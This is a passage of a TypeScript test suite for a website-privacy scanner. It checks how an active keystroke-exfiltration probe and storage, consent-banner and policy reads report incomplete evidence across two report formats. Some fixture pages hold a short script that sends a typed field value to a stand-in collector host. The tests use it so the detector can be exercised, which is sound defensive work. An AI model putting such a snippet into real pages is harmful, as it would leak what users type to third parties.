    { label: "requests past the request bound and no fields", typing: () => [],
      options: { candidates: 0, beforeTyping: Array.from({ length: MAX_PROBE_CAPTURED_REQUESTS + 1 }, () => beacon()) },
      reason: "evidence-cap-reached", typed: 0, unread: 0, testIncomplete: 1 },
    { label: "a URL past the capture bound and one untested field", typing: () => [],
      options: { fieldType: "number", beforeTyping: [longUrl] },
      reason: "evidence-cap-reached", typed: 0, unread: 0, testIncomplete: 1 },
    // A field later kept the value, but the only loss came before it.
    { label: "a URL past the capture bound before a field kept the value", typing: () => [beacon()],
      options: { beforeTyping: [longUrl] },
      reason: "evidence-cap-reached", typed: 1, unread: 0, testIncomplete: 1 },
    // Losses from the first keystroke on.
    { label: "a loss before typing and another during it", typing: () => [longUrl], options: { beforeTyping: [longUrl] },
      reason: "evidence-cap-reached", typed: 1, unread: 1, testIncomplete: 0 },
    { label: "an unreadable body while a field refused the value", typing: () => [unreadable], options: { accepted: false },
      reason: "scan-failed", typed: 0, unread: 1, testIncomplete: 1 },
    { label: "an unreadable body before typing threw", typing: () => [unreadable], options: { typeThrows: true },
      reason: "scan-failed", typed: 0, unread: 1, testIncomplete: 1 },
    // The first keystroke fixes the point, not the last: this loss comes
    // before the second field's keystrokes and after the first's.
    { label: "an unreadable body while typing the first of two fields",
      typing: (() => {
        let calls = 0;
        return () => (calls++ === 0 ? [unreadable] : []);
      })(),
      options: { candidates: 2 },
      reason: "scan-failed", typed: 1, unread: 1, testIncomplete: 0 }
  ];
  for (const { label, typing, options, reason, typed, unread, testIncomplete } of cases) {
    test(`the probe's request-loss line after ${label}`, async () => {
      const { outcome, warnings } = await probeWithTypedRequests(typing, options);
      assert.ok(outcome.status === "partial");
      assert.equal(outcome.reason, reason);
      assert.equal(typedDisclosures(warnings), typed);
      assert.equal(probeRequestUnreadLines(warnings), unread);
      assert.equal(probeTestIncompleteLines(warnings), testIncomplete);
      assert.equal(v1KeystrokeClaim(warnings, outcome.detection).allowed, false);
    });
  }
}

/** The display facts a v1 report with these warnings publishes. */
function v1DisplayFacts(warnings: readonly string[], detection: FingerprintDetectionSummary | null) {
  const input = makeScanReportV1() as ScanResult;
  input.summary.firstPartyDomain = "probe-fixture.net";
  input.conditions.requestedUrl = "https://probe-fixture.net/";
  input.conditions.finalUrl = "https://probe-fixture.net/";
  input.fingerprintDetections = detection ? [detection] : [];
  input.pixelEvents = [];
  input.cnameCloaks = [];
  input.warnings = [...warnings];
  const report = redactScanResultV1(input).report;
  return buildReportFacts(viewFromV1Report(report)).display;
}

/** The keystroke-exfiltration claim a v1 report with these warnings publishes. */
function v1KeystrokeClaim(warnings: readonly string[], detection: FingerprintDetectionSummary | null) {
  return v1DisplayFacts(warnings, detection).claims["keystroke-exfiltration"];
}

test("a probe that lost the subject after typing leaves v1 request evidence incomplete, as r2 does", async () => {
  // Its disclosure then says the probe's requests were omitted from the log,
  // and the scan records r2's dropped requests-family loss for the same
  // outcome. v1 readers used to read the log as complete beside that sentence.
  // The producer's own disclosure pins the reader's fragment.
  const beacon = (value: string) => ({
    url: () => `https://beacon.example/collect?v=${value}`,
    postData: () => null,
    isNavigationRequest: () => false,
    redirectedFrom: () => null
  });
  const leaveSubject = (location: { url: string }) => {
    location.url = "https://account.example.net/login";
  };
  for (const [label, options] of [
    ["while typing", { afterType: (_lifecycle: KeystrokeProbeLifecycle, location: { url: string }) => leaveSubject(location) }],
    ["during the wait", { duringWait: leaveSubject }]
  ] as const) {
    const { outcome, warnings } = await probeWithTypedRequests((value) => [beacon(value)], options);
    assert.ok(outcome.status === "partial" && outcome.subjectLost === true, label);
    assert.equal(warnings.filter((warning) => warning.includes("typed a synthetic test value")).length, 1, label);
    assert.equal(runHitKeystrokeProbeRequestsOmitted({ warnings: [...warnings] }), true, label);
    const facts = v1DisplayFacts([...warnings, ...keystrokeProbeScanWarnings(outcome, true)], outcome.detection);
    assert.equal(facts.evidence.requests.state, "censored", label);
    assert.equal(facts.claims["third-party-services"].allowed, false, label);
    assert.equal(facts.claims["keystroke-exfiltration"].allowed, false, label);
  }
  // A probe that kept the page reports its requests as retained.
  const complete = await probeWithTypedRequests((value) => [beacon(value)]);
  assert.equal(complete.outcome.status, "complete");
  assert.equal(runHitKeystrokeProbeRequestsOmitted({ warnings: [...complete.warnings] }), false);
  assert.equal(v1DisplayFacts(complete.warnings, complete.outcome.detection).evidence.requests.state, "complete");
});

for (const keptValue of [false, true]) {
  test(`a page that left the site during the input probe ${keptValue ? "after" : "before"} a field kept the value withholds on v1 each claim r2 withholds`, { timeout: 60_000 }, async () => {
    // The probe's route stops every navigation that makes a request while it
    // runs, so the page leaves for about:blank, which makes none, when it
    // reacts to the probe. The scan then leaves the probe's requests out of the
    // log, and r2 records dropped request and fingerprinting losses at the
    // probe's phase. v1 had only the probe's subject line, which is also added
    // where r2 records no family loss, and, once a field kept the value, the
    // typed-field disclosure's omitted tail, which says nothing about
    // fingerprinting: third-party services were benchmarked before a field
    // kept the value, and fingerprint APIs stood either way.
    const upstream = createServer((request, response) => {
      if (request.url?.startsWith("/t.js")) {
        response.writeHead(200, { "content-type": "text/javascript" });
        response.end("void 0;");
        return;
      }
      // The refusing field keeps no value and leaves on its first keystroke,
      // so the rest of the typing finds the page gone. The accepting field
      // leaves on the blur that follows its kept value.
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html>
        <title>Probe origin</title>
        <script src="http://tracker.example.net/t.js"></script>
        <input id="field">
        <script>
          ${keptValue
            ? "field.addEventListener('blur', () => { location.href = 'about:blank'; });"
            : "field.addEventListener('keydown', (event) => { event.preventDefault(); location.href = 'about:blank'; });"}
        </script>`);
    });
    await new Promise<void>((resolve, reject) => {
      upstream.once("error", reject);
      upstream.listen(0, "127.0.0.1", resolve);
    });
    const address = upstream.address();
    assert.ok(address && typeof address === "object");
    // r2 needs the consent-banner detector to have run; observe mode runs it
    // only as the flag-gated visibility read.
    const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
    try {
      const visit = await scanSiteWithMeasurement(
        { url: "http://www.probe-origin.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
        { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
      );
      const { result, measurement } = visit;
      assert.ok(measurement);
      const activePhase = measurement.measurement.phases.find((phase) => phase.kind === "active-probe");
      assert.ok(activePhase, "the probe must start on the recorded site");
      // The exit this case is about, not a neighbouring one a race could reach.
      const keystroke = measurement.measurement.detectors["keystroke-exfiltration"];
      assert.equal(keystroke.status, keptValue ? "partial" : "skipped");
      assert.equal(keystroke.reason, "load-failed");
      const typedDisclosures = result.warnings.filter((warning) => warning.includes("typed a synthetic test value"));
      assert.equal(typedDisclosures.length, keptValue ? 1 : 0);
      assert.equal(runHitKeystrokeProbeRequestsOmitted({ warnings: typedDisclosures }), keptValue);
      for (const family of ["requests", "fingerprinting"] as const) {
        assert.ok(
          measurement.measurement.qualityFacts.captureLoss.some((loss) =>
            loss.family === family && loss.kind === "dropped" && loss.phaseId === activePhase.phaseId
          ),
          family
        );
      }
      assert.equal(result.warnings.includes(ACTIVE_PROBE_SUBJECT_WARNING), true);
      assert.equal(result.warnings.filter((warning) => warning === KEYSTROKE_PROBE_PAGE_LEFT_WARNING).length, 1);

      const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
      assert.equal(v1Report.warnings.includes(KEYSTROKE_PROBE_PAGE_LEFT_WARNING), true);
      assert.ok(v1Report.requests.some((request) => request.thirdParty), "the fixture must record third-party traffic");
      for (const family of ["requests", "fingerprinting"] as const) {
        assert.equal(r2.evidence[family].state, "censored", family);
        assert.equal(v1.evidence[family].state, "censored", family);
      }
      // Cookies and storage were read before the probe, and the line leaves them.
      for (const family of ["cookies", "storage"] as const) {
        assert.equal(v1.evidence[family].state, "complete", family);
      }
      assertV1WithholdsEachClaimR2Withholds(r2, v1);
      assert.equal(r2.claims["third-party-services"].allowed, false);
      assert.equal(r2.claims["fingerprint-apis"].allowed, false);
    } finally {
      if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
      else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
      await closeSharedBrowserForTests();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });
}

test("every input probe exit that leaves the keystroke detector incomplete censors the v1 keystroke claim", async () => {
  // r2 withholds the keystroke claim whenever the detector ends other than
  // complete. v1 has no detector ledger, so each such exit must leave a line
  // its readers censor the claim for, and a complete probe must leave none.
  // Each exit's own warnings, with the line the scan adds for its outcome,
  // go through the real sanitizer, view and facts.
  const beacon = (value: string, overrides: Record<string, unknown> = {}) => ({
    url: () => `https://beacon.example/collect?v=${value}`,
    postData: () => null,
    isNavigationRequest: () => false,
    redirectedFrom: () => null,
    ...overrides
  });
  const leaveSubject = (_lifecycle: KeystrokeProbeLifecycle, location: { url: string }) => {
    location.url = "https://account.example.net/login";
  };
  const probeLines = [
    KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING,
    KEYSTROKE_PROBE_TEST_INCOMPLETE_WARNING,
    KEYSTROKE_PROBE_INCOMPLETE_WARNING
  ];
  // The scan skipped the probe for lack of time, so it has no outcome and
  // only the scan's own line.
  const unstarted = keystrokeProbeScanWarnings(null, true);
  assert.equal(v1KeystrokeClaim(unstarted, null).allowed, false, "the scan had no time left to start the probe");
  // A subject that was unavailable already carries its own line.
  assert.deepEqual(keystrokeProbeScanWarnings(null, false), []);

  const exits: [string, Awaited<ReturnType<typeof probeWithTypedRequests>>, string[]][] = [
    ["complete", await probeWithTypedRequests((value) => [beacon(value)]), []],
    ["no time left once started", await probeWithTypedRequests(() => [], { started: 0 }), []],
    ["a field refused the value", await probeWithTypedRequests(() => [], { accepted: false }), []],
    ["an unsupported field left untested", await probeWithTypedRequests(() => [], { fieldType: "number" }), []],
    [
      "a body cut at the capture bound",
      await probeWithTypedRequests((value) => [beacon(value, { postData: () => "x".repeat(MAX_CAPTURED_BODY_CHARS + 1) })]),
      []
    ],
    [
      "a URL past the capture bound",
      await probeWithTypedRequests(() => [
        beacon("", { url: () => `https://beacon.example/${"a".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}` })
      ]),
      []
    ],
    [
      "requests past the capture's request bound",
      await probeWithTypedRequests(() => Array.from({ length: MAX_PROBE_CAPTURED_REQUESTS + 1 }, () => beacon("none"))),
      []
    ],
    [
      "a URL past the capture bound on a page with no fields",
      await probeWithTypedRequests(() => [], {
        candidates: 0,
        beforeTyping: [beacon("", { url: () => `https://beacon.example/${"a".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}` })]
      }),
      []
    ],
    [
      "an unreadable body",
      await probeWithTypedRequests(() => [beacon("", { postData: () => { throw new Error("unreadable body"); } })]),
      []
    ],
    [
      "the probe's own wait threw",
      await probeWithTypedRequests(() => [], { duringWait: () => { throw new Error("target closed"); } }),
      []
    ],
    ["the subject lost after typing", await probeWithTypedRequests((value) => [beacon(value)], { afterType: leaveSubject }), []],
    [
      "the subject lost before any field kept the value",
      await probeWithTypedRequests(() => [], { accepted: false, afterType: leaveSubject }),
      []
    ],
    // The scan-level deadline handler adds the incomplete-probe line.
    [
      "cancelled by the scan deadline",
      await probeWithTypedRequests((value) => [beacon(value)], {
        afterType: (lifecycle) => {
          lifecycle.cancelled = true;
        }
      }),
      [KEYSTROKE_PROBE_INCOMPLETE_WARNING]
    ]
  ];
  for (const [label, { outcome, warnings }, scanLines] of exits) {
    const lines = [...warnings, ...keystrokeProbeScanWarnings(outcome, true), ...scanLines];
    const claim = v1KeystrokeClaim(lines, outcome.detection);
    assert.equal(claim.allowed, outcome.status === "complete", label);
    if (outcome.status === "complete") {
      assert.ok(lines.every((warning) => !probeLines.includes(warning)), label);
      assert.ok(lines.every((warning) => !warning.includes("left the recorded site")), label);
    }
  }
});

test("a stopped navigation counts as carrying the value in any encoding, or when it cannot be read", () => {
  const sentinel = createSentinel("0123456789ab");
  const encodings = sentinelEncodings(sentinel);
  const hex = Buffer.from(sentinel, "utf8").toString("hex");
  const sha256 = createHash("sha256").update(sentinel).digest("hex");
  const navigation = (url: string, postData: () => string | null = () => null) => ({ url: () => url, postData });
  const carries = (request: ReturnType<typeof navigation>) =>
    blockedNavigationMayCarrySentinel(request, encodings, "www.example.com");

  assert.equal(carries(navigation(`https://collector.example.net/c?v=${sentinel}`)), true);
  assert.equal(carries(navigation(`https://collector.example.net/c?h=${sha256.toUpperCase()}`)), true);
  assert.equal(carries(navigation("https://collector.example.net/c", () => `v=${hex}`)), true);
  // What a navigation carried is unknown when its body or URL was not read.
  assert.equal(
    carries(navigation("https://collector.example.net/c", () => {
      throw new Error("unreadable body");
    })),
    true
  );
  assert.equal(carries(navigation(`https://collector.example.net/${"a".repeat(MAX_RECORDED_REQUEST_URL_CHARS)}`)), true);
  assert.equal(
    carries(navigation("https://collector.example.net/c", () => "x".repeat(MAX_CAPTURED_BODY_CHARS + 1))),
    true
  );
  // First party, or no value: nothing a third party could have received.
  assert.equal(carries(navigation(`https://www.example.com/search?q=${sentinel}`)), false);
  assert.equal(carries(navigation("https://collector.example.net/c?v=other", () => "v=other")), false);
});

for (const variant of ["child-frame", "main-frame"] as const) {
  test(`a ${variant} navigation the input probe stops while it carries the test value leaves the probe incomplete`, { timeout: 30_000 }, async () => {
    // The stopped navigation never loaded, so it is not a leak and names no
    // recipient. It was still the typed value on its way to a third party:
    // published as a complete probe, the report allowed "no typed value left
    // this page" over the one request that carried it, with nothing but a
    // request-family loss behind it.
    const paths: string[] = [];
    const upstream = createServer((request, response) => {
      paths.push(request.url ?? "");
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>Probe navigation carrying the value</title>
        <input id="field"><iframe id="frame" src="about:blank"></iframe>
        <script>field.addEventListener('blur', () => {
          const target = 'http://collector.example.net/collect?v=' + encodeURIComponent(field.value);
          ${variant === "main-frame" ? "location.href = target;" : "frame.src = target;"}
        });</script>`);
    });
    await new Promise<void>((resolve, reject) => {
      upstream.once("error", reject);
      upstream.listen(0, "127.0.0.1", resolve);
    });
    const address = upstream.address();
    assert.ok(address && typeof address === "object");
    const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
    try {
      const visit = await scanSiteWithMeasurement(
        { url: "http://probe-subject.example.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
        { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
      );
      const { result, measurement } = visit;
      assert.ok(measurement);
      assert.ok(paths.every(path => !path.startsWith("/collect")), "the stopped navigation must never reach the network");
      assert.ok(result.warnings.some(warning => warning.includes("Observed requests during typing")), "the probe typed");
      // The page stayed on the subject, so this is not the subject-loss path.
      assert.ok(result.warnings.every(warning => !warning.includes("left the recorded site before or during the active input probe")));
      const activePhase = measurement.measurement.phases.find(phase => phase.kind === "active-probe");
      assert.ok(activePhase);
      assert.deepEqual(measurement.measurement.detectors["keystroke-exfiltration"], {
        version: measurement.measurement.detectors["keystroke-exfiltration"].version,
        status: "partial",
        reason: "scan-failed",
        phaseId: activePhase.phaseId
      });
      assert.ok(measurement.measurement.qualityFacts.captureLoss.some(loss =>
        loss.family === "detector-output" && loss.detail === "keystroke-probe" && loss.phaseId === activePhase.phaseId
      ));
      assert.equal(result.fingerprintDetections?.some(detection => detection.kind === "keystroke-exfiltration") ?? false, false);
      assert.equal(result.warnings.filter(warning => warning === KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING).length, 1);
      assert.equal(result.warnings.filter(warning => warning === KEYSTROKE_PROBE_NAVIGATION_STOPPED_WARNING).length, 1);
      assert.equal(result.warnings.includes(KEYSTROKE_PROBE_TEST_INCOMPLETE_WARNING), false);

      const r2View = viewFromV2(
        toPublicScanReportR2(
          buildRuntimeScanReportV2R2(visit, "public-api", {
            SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
          } as NodeJS.ProcessEnv)
        ),
        2
      );
      // The admitted lines survive the public r2 boundary verbatim too.
      assert.equal(r2View.runs[0].warnings.includes(KEYSTROKE_PROBE_REQUEST_UNREAD_WARNING), true);
      assert.equal(r2View.runs[0].warnings.includes(KEYSTROKE_PROBE_NAVIGATION_STOPPED_WARNING), true);
      const facts = buildReportFacts(r2View);
      const claim = facts.display.claims["keystroke-exfiltration"];
      assert.equal(claim.allowed, false);
      assert.ok(claim.blockers.includes("detector-incomplete"));
      assert.ok(claim.blockers.includes("family-censored"));

      // The v1 wire of the same visit has no detector ledger. It used to
      // publish the allowed negative r2 withholds, and before this epoch it
      // named the frame's recipient instead.
      const v1Claim = buildReportFacts(viewFromV1Report(result)).display.claims["keystroke-exfiltration"];
      assert.equal(v1Claim.allowed, false);
      assert.deepEqual(v1Claim.blockers, ["family-censored"]);

      // The stopped navigation is also lost request coverage, whether or not
      // it carried the value: r2 censors the request family. The public v1
      // report of the same visit used to read its request log as complete,
      // stay in the corpus population and benchmark third-party services.
      const r2Run = r2View.runs[0];
      assert.equal(facts.display.claims["third-party-services"].allowed, false);
      assert.ok(facts.display.claims["third-party-services"].blockers.includes("family-censored"));
      assert.equal(runInCorpusDistributionPopulation(r2Run), false);
      const v1View = viewFromV1Report(redactScanResultV1(result).report);
      const v1Services = buildReportFacts(v1View).display.claims["third-party-services"];
      assert.equal(v1Services.allowed, false);
      assert.deepEqual(v1Services.blockers, ["family-censored"]);
      assert.equal(v1Services.benchmarkAllowed, false);
      assert.equal(runInCorpusDistributionPopulation(v1View.runs[0]), false);
      assert.equal(requestEvidenceState(v1View.runs[0]), requestEvidenceState(r2Run));
      assert.notEqual(requestEvidenceState(v1View.runs[0]), "complete");
    } finally {
      if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
      else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
      await closeSharedBrowserForTests();
      await new Promise<void>(resolve => upstream.close(() => resolve()));
    }
  });
}

test("a storage read v1 publishes that was cut at its bounds withholds storage keys on v1 as r2 does", { timeout: 60_000 }, async () => {
  // A key past the key bound is left out of the read, which records a
  // truncated storage-snapshot loss. On the end-of-visit read, the one v1
  // publishes, r2 censors the storage family and withholds storage keys; v1
  // published the cut list with no line, so its reader allowed and
  // benchmarked the claim. The passive-boundary read of a consent visit is
  // not the read v1 publishes while the page stays on the site (it is only
  // when the page leaves before its state is kept, under that departure's
  // own line), so a key the click removes cuts that read alone and adds no
  // line.
  const longKey = "k".repeat(MAX_CAPTURED_STORAGE_KEY_CHARS + 1);
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    if (host === "www.storage-passive.net") {
      response.end(`<!doctype html><title>Passive storage fixture</title>
        <script>
          localStorage.setItem("seen", "1");
          localStorage.setItem(${JSON.stringify(longKey)}, "1");
          window.acceptAll = () => {
            localStorage.removeItem(${JSON.stringify(longKey)});
            document.getElementById("consent-banner").hidden = true;
          };
        </script>
        <div id="consent-banner"><button onclick="acceptAll()">Accept all</button></div>`);
      return;
    }
    response.end(`<!doctype html><title>Storage cut fixture</title>
      <script>
        localStorage.setItem("seen", "1");
        localStorage.setItem(${JSON.stringify(longKey)}, "1");
      </script>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  const options = {
    publicUrlAlreadyVerified: true,
    verifyPublicUrl: async () => undefined,
    resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 as const }],
    connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
    resolveCnameChain: async () => []
  };
  try {
    const cut = await scanSiteWithMeasurement(
      { url: "http://www.storage-cut.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      options
    );
    assert.equal(cut.result.storage.length, 1, "the read keeps the key inside its bounds");
    assert.deepEqual(
      cut.measurement.measurement.qualityFacts.captureLoss.filter((loss) => loss.family === "storage"),
      [{ family: "storage", phaseId: 0, kind: "truncated", count: 1, detail: "storage-snapshot" }]
    );
    assert.equal(cut.result.warnings.includes(STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING), true);
    const { r2, v1, v1Report } = bothWireDisplayFacts(cut);
    assert.equal(v1Report.warnings.includes(STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING), true, "the sanitizer admits the line");
    assert.equal(r2.evidence.storage.state, "censored");
    assert.equal(v1.evidence.storage.state, "censored");
    assert.equal(r2.claims["storage-keys"].allowed, false);
    assert.equal(v1.claims["storage-keys"].allowed, false);
    assert.equal(v1.claims["storage-keys"].benchmarkAllowed, false);
    for (const family of ["requests", "cookies", "fingerprinting", "detector-output"] as const) {
      assert.equal(v1.evidence[family].state, "complete", family);
    }
    assertV1WithholdsEachClaimR2Withholds(r2, v1);

    // The same read failing outright publishes no storage and records the loss
    // as dropped. The hook makes the page's storage collector call throw.
    const failed = await scanSiteWithMeasurement(
      { url: "http://www.storage-cut.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        ...options,
        duringSubjectStateReadsForTests: async (page) => {
          type Evaluate = (...args: unknown[]) => Promise<unknown>;
          const evaluate = (page.evaluate as Evaluate).bind(page);
          (page as unknown as { evaluate: Evaluate }).evaluate = async (...args) => {
            if ((args[1] as { method?: unknown } | undefined)?.method === "storage") {
              throw new Error("synthetic storage read failure");
            }
            return evaluate(...args);
          };
        }
      }
    );
    assert.equal(failed.result.storage.length, 0);
    assert.deepEqual(
      failed.measurement.measurement.qualityFacts.captureLoss.filter((loss) => loss.family === "storage"),
      [{ family: "storage", phaseId: 0, kind: "dropped", count: 1, detail: "storage-snapshot" }]
    );
    assert.equal(failed.result.warnings.includes(STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING), true);
    const failedFacts = bothWireDisplayFacts(failed);
    assert.equal(failedFacts.v1.claims["storage-keys"].allowed, false);
    assertV1WithholdsEachClaimR2Withholds(failedFacts.r2, failedFacts.v1);

    const passive = await scanSiteWithMeasurement(
      { url: "http://www.storage-passive.net/", device: "desktop", gpcEnabled: false, consentMode: "accept-all" },
      options
    );
    assert.equal(passive.result.consentInteraction?.clicked, true, "the fixture's control must register the click");
    const phaseOf = (kind: string) =>
      passive.measurement.measurement.phases.find((phase) => phase.kind === kind)?.phaseId ?? null;
    // The fixture sets the long key again on the verification reload, which
    // the reload's own read also reports; neither read is published on v1.
    assert.deepEqual(
      passive.measurement.measurement.qualityFacts.captureLoss
        .filter((loss) => loss.family === "storage")
        .map((loss) => [loss.phaseId, loss.kind, loss.detail]),
      [
        [phaseOf("passive-load"), "truncated", "storage-snapshot"],
        [phaseOf("post-choice-reload"), "truncated", "storage-snapshot"]
      ],
      "the end-of-visit read at the consent phase was not cut"
    );
    assert.notEqual(phaseOf("consent-interaction"), null);
    assert.equal(passive.result.storage.length, 1);
    assert.equal(passive.result.warnings.includes(STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING), false);
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("an observe-mode banner check that read no frame or not every frame withholds the consent-banner claim on v1 as r2 does", { timeout: 60_000 }, async () => {
  // Observe mode's one banner-visibility read ends the consent-banner detector
  // failed when it read no frame and partial when it could not read an
  // attached frame, and r2 withholds the consent-banner claim, which the calm
  // headline requires. v1 carries no consent evidence in observe mode and no
  // detector ledger, so it had no line and its reader allowed the claim.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      host === "www.banner-frame.net"
        ? "<!doctype html><title>Banner frame fixture</title><iframe title=\"Embedded\"></iframe><p>fixture</p>"
        : "<!doctype html><title>Banner main fixture</title><p>fixture</p>"
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  const options = {
    publicUrlAlreadyVerified: true,
    verifyPublicUrl: async () => undefined,
    resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 as const }],
    connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
    resolveCnameChain: async () => []
  };
  try {
    // No frame read: the main frame's banner search rejects, as for a
    // document replaced mid-read.
    let mainFrameSearches = 0;
    const unread = await scanSiteWithMeasurement(
      { url: "http://www.banner-main.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        ...options,
        beforePassiveShieldsBoundaryForTests: async (page) => {
          const main = page.mainFrame();
          type Evaluate = (...args: unknown[]) => Promise<unknown>;
          const evaluate = (main.evaluate as Evaluate).bind(main);
          Object.defineProperty(main, "evaluate", {
            configurable: true,
            writable: true,
            value: async (...args: unknown[]) => {
              if (typeof args[0] === "function" && args[0].name === "findVisibleConsentControl") {
                mainFrameSearches += 1;
                throw new Error("Execution context was destroyed, most likely because of a navigation");
              }
              return evaluate(...args);
            }
          });
        }
      }
    );
    assert.equal(mainFrameSearches, 1);
    // An attached subframe it could not read beside a readable main frame.
    const partial = await scanSiteWithMeasurement(
      { url: "http://www.banner-frame.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        ...options,
        beforeConsentVisibilitySubframeEvaluationForTests: async (frame) => {
          assert.equal(frame.isDetached(), false);
          rejectNextFrameEvaluation(frame);
        }
      }
    );
    for (const [visit, status, reason] of [
      [unread, "failed", "engine-unavailable"],
      [partial, "partial", "scan-failed"]
    ] as const) {
      assert.deepEqual(visit.measurement.measurement.detectors["consent-banner"], {
        version: DETECTOR_VERSIONS["consent-banner"],
        status,
        reason,
        phaseId: 0
      });
      assert.deepEqual(
        visit.measurement.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "consent-banner"),
        [{ family: "detector-output", phaseId: 0, kind: "dropped", count: 1, detail: "consent-banner" }],
        status
      );
      assert.equal(visit.result.warnings.includes(CONSENT_BANNER_CHECK_INCOMPLETE_WARNING), true, status);
      const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
      assert.equal(v1Report.warnings.includes(CONSENT_BANNER_CHECK_INCOMPLETE_WARNING), true, status);
      assert.equal(r2.claims["consent-banner"].allowed, false, status);
      assert.equal(v1.claims["consent-banner"].allowed, false, status);
      assertV1WithholdsEachClaimR2Withholds(r2, v1);
    }
    // A check that read every frame and found no banner is complete, and
    // adds no line.
    const complete = await scanSiteWithMeasurement(
      { url: "http://www.banner-frame.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      options
    );
    assert.equal(complete.measurement.measurement.detectors["consent-banner"].status, "complete");
    assert.equal(complete.result.warnings.includes(CONSENT_BANNER_CHECK_INCOMPLETE_WARNING), false);
    assert.equal(bothWireDisplayFacts(complete).v1.claims["consent-banner"].allowed, true);
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a policy read after a cut link search withholds the privacy-policy claim on v1 as r2 does", { timeout: 60_000 }, async () => {
  // The search keeps at most twelve candidates. With more policy links after
  // them, a link it never reached may be the policy, so r2 records a
  // policy-link-candidates loss and withholds the privacy-policy claim even
  // though the first candidate was read. v1 published the read policy with no
  // line, and its reader allowed the claim.
  const policyText = "We collect information and use cookies for analytics and advertising. ".repeat(12);
  const upstream = createServer((request, response) => {
    const url = request.url ?? "/";
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    if (url.startsWith("/privacy")) {
      response.end(`<!doctype html><title>Privacy</title><h1>Privacy Policy</h1><p>${policyText}</p>`);
      return;
    }
    response.end(`<!doctype html><title>Policy search fixture</title><main><p>fixture</p>
      <a href="/privacy">Privacy Policy</a>
      ${Array.from({ length: 14 }, (_, index) => `<a href="/privacy-${index}">Privacy notice ${index}</a>`).join("")}
      </main>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://www.policy-search.net/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
